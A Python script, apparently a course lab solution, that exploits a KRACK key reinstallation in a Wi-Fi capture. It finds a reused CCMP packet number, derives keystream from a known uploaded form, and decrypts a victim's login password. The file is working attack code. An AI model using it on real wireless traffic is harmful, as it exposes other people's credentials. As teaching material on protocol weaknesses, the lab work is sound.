"""Lab 3, Task 2: recover the login password after a KRACK key reinstallation.

Usage: python3 task2_krack.py capture-8-3.pcap expense-form.txt
(requires: pip install scapy)
"""
import sys

from scapy.all import rdpcap, Dot11, Dot11CCMP

VICTIM = "a4:83:e7:06:57:69"
HEADER_LEN = 8 + 20 + 20  # LLC/SNAP + IPv4 + TCP headers, before the TCP payload


def packet_number(ccmp):
    return (ccmp.PN0 | (ccmp.PN1 << 8) | (ccmp.PN2 << 16)
            | (ccmp.PN3 << 24) | (ccmp.PN4 << 32) | (ccmp.PN5 << 40))


def main():
    capture_path, form_path = sys.argv[1], sys.argv[2]
    by_pn = {}
    for frame in rdpcap(capture_path):
        if not frame.haslayer(Dot11CCMP) or frame[Dot11].addr2 != VICTIM:
            continue
        ccmp = frame[Dot11CCMP]
        by_pn.setdefault(packet_number(ccmp), []).append(bytes(ccmp.data))

    known_plaintext = open(form_path, "rb").read()  # the uploaded form, byte for byte

    # Every PN gets reused once the key is reinstalled, but only one of them
    # carried the form upload: its ciphertext is exactly HEADER_LEN + form size.
    expected_len = HEADER_LEN + len(known_plaintext) + 8  # +8 for the CCMP MIC
    reused_pn = next(pn for pn, bodies in by_pn.items()
                      if len(bodies) == 2 and max(len(b) for b in bodies) == expected_len)
    before, after = sorted(by_pn[reused_pn], key=len, reverse=True)
    recoverable = len(after) - HEADER_LEN

    keystream = bytes(a ^ b for a, b in
                       zip(known_plaintext[:recoverable], before[HEADER_LEN:HEADER_LEN + recoverable]))
    recovered = bytes(a ^ b for a, b in zip(after[HEADER_LEN:HEADER_LEN + recoverable], keystream))

    print(recovered.decode(errors="replace"))


if __name__ == "__main__":
    main()
